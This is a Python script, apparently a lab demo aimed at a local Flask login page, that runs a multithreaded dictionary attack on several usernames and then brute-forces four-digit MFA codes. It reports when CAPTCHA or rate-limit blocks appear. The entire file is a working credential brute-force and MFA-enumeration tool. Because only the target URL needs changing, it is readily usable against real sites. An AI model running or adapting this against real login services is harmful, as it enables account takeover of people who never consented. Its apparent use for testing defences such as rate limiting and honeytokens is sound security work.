import requests
import time
import random
import string
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed

# ================= CONFIGURATION =================

TARGET = "http://127.0.0.1:5000/login"   # Flask server login URL
# Danh sách user mục tiêu (bao gồm cả Honeytoken)
DEFAULT_USERS = ["alice", "rabbit", "goldship", "admin_backup"] 
PASSWORD_FILE = "passwords.txt"          # Dictionary file for passwords
MFA_CODE_FILE = "mfa_codes.txt"          # Dictionary file for MFA codes

# Password-attack settings
LIMIT_TRIES = 50                         # Max passwords to try per user

# MFA-attack settings
MFA_LIMIT_TRIES = 50                     # Max MFA codes to try per user

# Concurrency / performance
USE_THREADS = True                       # Dùng đa luồng cho nhanh
MAX_WORKERS = 5                          # Số luồng chạy song song
DELAY = 0.0                              # Delay (nếu không dùng thread)


# ================= HELPER FUNCTIONS =================

def load_passwords(path: str) -> list[str]:
    """Load non-empty lines from the password dictionary file."""
    try:
        with open(path, encoding="utf-8") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Error: File '{path}' not found.")
        return []


def load_mfa_codes(path: str) -> list[str]:
    """Load non-empty lines from the MFA code dictionary file."""
    try:
        with open(path, encoding="utf-8") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Error: File '{path}' not found.")
        return []


def score_password(pwd: str) -> int:
    """Simple heuristic score for visualization only."""
    score = len(pwd)
    if any(c.isdigit() for c in pwd): score += 5
    if pwd and pwd[0].isupper(): score += 2
    if any(c in string.punctuation for c in pwd): score += 5
    return score


def http_login(username: str, password: str, mfa_code: str | None = None):
    """Send a POST /login request."""
    data = {"username": username, "password": password}
    if mfa_code is not None:
        data["mfa_code"] = mfa_code

    try:
        resp = requests.post(TARGET, data=data)
        return resp.status_code, resp.text
    except Exception as e:
        return None, str(e)


# ================= ATTACK LOGIC =================

def attack_password_phase(username: str, passwords: list[str]):
    """
    Try to discover the correct password for `username`.
    """
    candidates = list(passwords)
    random.shuffle(candidates) # Xáo trộn để mô phỏng ngẫu nhiên

    if LIMIT_TRIES is not None and len(candidates) > LIMIT_TRIES:
        candidates = candidates[:LIMIT_TRIES]

    print(f"[+] Loaded {len(passwords)} candidate passwords.")
    print(f"[+] Prepared {len(candidates)} passwords to try (limit={LIMIT_TRIES}).")

    attempts_done = 0
    found_password = None
    needs_mfa = False
    blocked = False

    overall_start = time.perf_counter()

    # Hàm worker để chạy trong Thread
    def worker(pwd: str, idx: int):
        status, text = http_login(username, pwd, mfa_code=None)
        return idx, pwd, status, text

    # --- CHẾ ĐỘ ĐA LUỒNG (THREADING) ---
    if USE_THREADS and MAX_WORKERS > 1:
        print("[*] Running attacks in parallel threads...")
        attack_start = time.perf_counter()
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
            futures = {
                executor.submit(worker, pwd, i): i
                for i, pwd in enumerate(candidates, start=1)
            }

            for future in as_completed(futures):
                idx, pwd, status, text = future.result()
                attempts_done += 1
                elapsed = time.perf_counter() - attack_start
                sc = score_password(pwd)

                line = f"{idx:03d}. t={elapsed:7.4f}s | '{pwd}' (score={sc}) -> status={status}"
                end = ""

                # 1. Đăng nhập thành công
                if status == 200 and "Login Successful" in text:
                    found_password = pwd
                    needs_mfa = False
                    line += " -> [$$$] Password FOUND (no MFA required)"
                    print(line)
                    break # Dừng ngay lập tức
                
                # 2. Phát hiện CAPTCHA (Server trả về 200 nhưng nội dung là CAPTCHA)
                elif "Security Check" in text or "WRONG CAPTCHA" in text:
                     line += " -> [!] CAPTCHA Detected (Bot cannot solve)"
                     # Bot vẫn tiếp tục chạy để demo việc bị Block IP sau này
                     print(line)

                # 3. Password đúng nhưng cần MFA
                elif status == 401 and "Invalid MFA code" in text:
                    found_password = pwd
                    needs_mfa = True
                    line += " -> [$$$] Password correct, MFA required"
                    print(line)
                    break # Dừng để chuyển sang pha MFA

                # 4. Bị chặn IP (Rate Limit)
                elif status == 429:
                    blocked = True
                    line += " -> [X] BLOCKED by Server (Rate Limit 429)"
                    print(line)
                    break # Bị chặn rồi thì dừng luôn

                # 5. Sai pass bình thường
                else:
                    print(line)

    # --- CHẾ ĐỘ TUẦN TỰ (SEQUENTIAL) ---
    else:
        print("[*] Running attacks sequentially...")
        attack_start = time.perf_counter()
        for i, pwd in enumerate(candidates, start=1):
            status, text = http_login(username, pwd, mfa_code=None)
            attempts_done += 1
            elapsed = time.perf_counter() - attack_start
            
            # Logic xử lý tương tự như trên...
            if status == 200 and "Login Successful" in text:
                found_password = pwd
                needs_mfa = False
                print(f" -> [$$$] Password FOUND: {pwd}")
                break
            
            if status == 429:
                blocked = True
                print(f" -> [X] BLOCKED by Server")
                break

            # ... (Các case khác tương tự)
            time.sleep(DELAY)

    overall_end = time.perf_counter()
    total_time = overall_end - overall_start
    return found_password, needs_mfa, attempts_done, total_time, blocked


def attack_mfa_phase(username: str, password: str, mfa_codes: list[str]):
    """
    Brute-force MFA code (Only runs if password was found).
    """
    candidates = [c for c in mfa_codes if c.isdigit() and len(c) == 4]

    if MFA_LIMIT_TRIES is not None and len(candidates) > MFA_LIMIT_TRIES:
        candidates = candidates[:MFA_LIMIT_TRIES]

    print(f"[+] Prepared {len(candidates)} MFA codes to try (limit={MFA_LIMIT_TRIES}).")

    attempts_done = 0
    found_code = None
    blocked = False

    overall_start = time.perf_counter()

    # Luôn chạy tuần tự cho MFA để giữ đúng thứ tự từ điển
    print("[*] Running MFA attacks sequentially (top-down)...")
    attack_start = time.perf_counter()

    for i, code in enumerate(candidates, start=1):
        status, text = http_login(username, password, mfa_code=code)
        attempts_done += 1
        elapsed = time.perf_counter() - attack_start

        line = f"{i:03d}. t={elapsed:7.4f}s | code='{code}' -> status={status}"

        if status == 200 and "Login Successful" in text:
            found_code = code
            line += " -> [$$$] MFA code FOUND"
            print(line)
            break

        if status == 429:
            blocked = True
            line += " -> [X] BLOCKED by Rate Limiting"
            print(line)
            break
        
        print(line)
        time.sleep(DELAY)

    overall_end = time.perf_counter()
    total_time = overall_end - overall_start
    return found_code, attempts_done, total_time, blocked


def main():
    # 1. Chọn user mục tiêu (từ tham số dòng lệnh hoặc mặc định)
    if len(sys.argv) >= 2:
        target_users = [sys.argv[1]]
    else:
        target_users = DEFAULT_USERS

    # 2. Load Từ điển
    passwords = load_passwords(PASSWORD_FILE)
    if not passwords: return

    mfa_codes = load_mfa_codes(MFA_CODE_FILE)

    # 3. Vòng lặp tấn công từng User
    for username in target_users:
        print(f"\n{'='*20} ATTACKING USER: {username} {'='*20}")

        # ----- PHA 1: PASSWORD -----
        pw, needs_mfa, attempts, total_time, blocked = attack_password_phase(username, passwords)

        # In kết quả pha 1
        speed = attempts / total_time if attempts > 0 and total_time > 0 else 0.0
        print(f"\n--- SUMMARY (PASSWORD PHASE for {username}) ---")
        print(f"Attempts: {attempts} | Time: {total_time:.4f}s | Speed: {speed:.2f} req/s")

        if blocked:
            print("[!] Result: Attack FAILED (Blocked by Server 429).")
            continue
        elif pw is None:
            print("[!] Result: Password not found in dictionary.")
            continue
        
        # Nếu tìm thấy pass
        if not needs_mfa:
            print(f"[SUCCESS] Account CRACKED! User: '{username}', Pass: '{pw}' (No MFA).")
            continue
        
        print(f"[+] Password verified: '{pw}'. Proceeding to MFA attack...")

        # ----- PHA 2: MFA -----
        if not mfa_codes:
            print("[!] No MFA codes loaded.")
            continue

        print(f"\n[*] Starting MFA attack for user '{username}'...")
        code, attempts_mfa, total_time_mfa, blocked_mfa = attack_mfa_phase(username, pw, mfa_codes)

        if blocked_mfa:
             print("[!] Result: MFA Attack FAILED (Blocked by Server 429).")
        elif code:
             print(f"[SUCCESS] Account CRACKED! User: '{username}', Pass: '{pw}', MFA: '{code}'.")
        else:
             print("[!] MFA code not found in dictionary.")

if __name__ == "__main__":
    main()